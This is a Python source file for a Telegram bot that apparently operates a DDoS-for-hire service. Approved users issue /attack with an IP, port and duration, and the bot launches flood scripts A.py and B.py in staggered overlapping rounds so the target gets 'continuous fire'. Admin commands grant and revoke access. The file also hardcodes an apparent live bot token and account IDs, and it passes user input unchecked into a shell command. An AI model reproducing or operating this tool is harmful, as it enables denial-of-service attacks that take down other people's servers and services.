import telebot
import subprocess
import logging
import time
import threading
import os

# ---------- CONFIG ----------
TOKEN = '8961015361:AAEe7I6RZKaVJY_4-i3oEMVuOdw9038x-Fw'
OWNER_ID = "6645114631"
ADMIN_IDS = ["7607761094", "6645114631"]
USER_FILE = "users.txt"
# ---------------------------

logging.basicConfig(filename='bot.log', level=logging.DEBUG,
                    format='%(asctime)s - %(levelname)s - %(message)s')
bot = telebot.TeleBot(TOKEN)

# Load approved users
def read_users():
    try:
        with open(USER_FILE, "r") as f:
            return [line.split()[0] for line in f.readlines()]
    except FileNotFoundError:
        return []
allowed_user_ids = read_users()

# Cooldown tracking (seconds between attacks per user)
user_last_attack = {}

def log_command(user_id, target, port, duration):
    user_info = bot.get_chat(user_id)
    username = f"@{user_info.username}" if user_info.username else f"UserID: {user_id}"
    with open("log.txt", "a") as f:
        f.write(f"Username: {username}\nTarget: {target}\nPort: {port}\nTime: {duration}\n\n")

def run_attack_script(script_name, target, port, duration):
    """Launch one attack script (non‑blocking)."""
    cmd = f"python {script_name} {target} {port} {duration}"
    print(f"[LAUNCH] {cmd}")   # visible in console
    with open("attack_launch.log", "a") as log:
        log.write(f"{time.ctime()} - {cmd}\n")
    subprocess.Popen(cmd, shell=True)

def schedule_overlapping_attacks(target, port, total_seconds):
    """
    Schedule A.py at 0, 30, 60,... and B.py at 15, 45, 75,...
    Each runs for 30 seconds. Stops when total_seconds is exceeded.
    """
    start_time = time.time()
    round_duration = 30
    offset = 15
    round_num = 0
    while True:
        elapsed = time.time() - start_time
        if elapsed >= total_seconds:
            break
        # A.py at 0, 30, 60...
        a_start = round_num * round_duration
        if a_start < total_seconds + round_duration:
            delay_a = max(0, a_start - elapsed)
            threading.Timer(delay_a, run_attack_script, args=("A.py", target, port, round_duration)).start()
        # B.py at 15, 45, 75...
        b_start = round_num * round_duration + offset
        if b_start < total_seconds + round_duration:
            delay_b = max(0, b_start - elapsed)
            threading.Timer(delay_b, run_attack_script, args=("B.py", target, port, round_duration)).start()
        round_num += 1
        time.sleep(0.5)   # avoid flooding timer system

def start_attack_reply(message, target, port, total_seconds):
    response = (
        f"🚀 **Overlapping Attack Initiated!** 🚀\n\n"
        f"🌴 **Target IP:** {target}\n"
        f"🔌 **Target Port:** {port}\n"
        f"⏳ **Total Duration:** {total_seconds} seconds\n\n"
        f"✅ **Attack in Progress**\n"
        f"⚡ No gaps – continuous fire!"
    )
    bot.reply_to(message, response)

# ---------- COMMAND HANDLERS ----------
@bot.message_handler(commands=['attack'])
def handle_attack(message):
    user_id = str(message.chat.id)
    if user_id not in allowed_user_ids:
        bot.reply_to(message, "🚫 **Unauthorized!** Contact admin.")
        return

    # Cooldown (180 seconds)
    now = time.time()
    last = user_last_attack.get(user_id, 0)
    wait = 80 - (now - last)
    if wait > 0:
        bot.reply_to(message, f"⏳ Please wait {wait:.0f} seconds before another attack.")
        return

    parts = message.text.split()
    if len(parts) != 4:
        bot.reply_to(message, "Usage: /attack <IP> <PORT> <TOTAL_DURATION>")
        return

    _, target, port_str, dur_str = parts
    try:
        port = int(port_str)
        total = int(dur_str)
    except ValueError:
        bot.reply_to(message, "Port and duration must be numbers.")
        return

    if total > 600:   # max 10 minutes (adjustable)
        bot.reply_to(message, "❌ Max total duration is 600 seconds.")
        return

    user_last_attack[user_id] = now
    log_command(user_id, target, port, total)
    start_attack_reply(message, target, port, total)

    # Start overlapping attacks in background (non‑blocking)
    threading.Thread(target=schedule_overlapping_attacks,
                     args=(target, port, total),
                     daemon=True).start()

# Approve user
@bot.message_handler(commands=['approveuser'])
def approve_user(message):
    user_id = str(message.chat.id)
    if user_id != OWNER_ID and user_id not in ADMIN_IDS:
        bot.reply_to(message, "❌ Only admins can approve users.")
        return
    parts = message.text.split()
    if len(parts) != 3:
        bot.reply_to(message, "Usage: /approveuser <user_id> <duration>")
        return
    _, new_user, duration = parts
    if new_user in allowed_user_ids:
        bot.reply_to(message, f"❌ User {new_user} already approved.")
        return
    allowed_user_ids.append(new_user)
    with open(USER_FILE, "a") as f:
        f.write(f"{new_user} {duration}\n")
    bot.reply_to(message, f"✅ User {new_user} approved for {duration}s attack limit.")

# Remove user
@bot.message_handler(commands=['removeuser'])
def remove_user(message):
    user_id = str(message.chat.id)
    if user_id != OWNER_ID and user_id not in ADMIN_IDS:
        bot.reply_to(message, "❌ Only admins can remove users.")
        return
    parts = message.text.split()
    if len(parts) != 2:
        bot.reply_to(message, "Usage: /removeuser <user_id>")
        return
    _, rem_user = parts
    if rem_user not in allowed_user_ids:
        bot.reply_to(message, f"❌ User {rem_user} not found.")
        return
    allowed_user_ids.remove(rem_user)
    with open(USER_FILE, "w") as f:
        for uid in allowed_user_ids:
            f.write(f"{uid}\n")
    bot.reply_to(message, f"🗑️ User {rem_user} removed.")

# ---------- POLLING ----------
def start_polling():
    while True:
        try:
            bot.polling(none_stop=True, interval=0)
        except Exception as e:
            logging.error(f"Polling error: {e}")
            time.sleep(10)

if __name__ == "__main__":
    print("[+] Bot started – overlapping attack engine ready (A.py & B.py).")
    print("[+] Make sure A.py and B.py are in the same directory.")
    start_polling()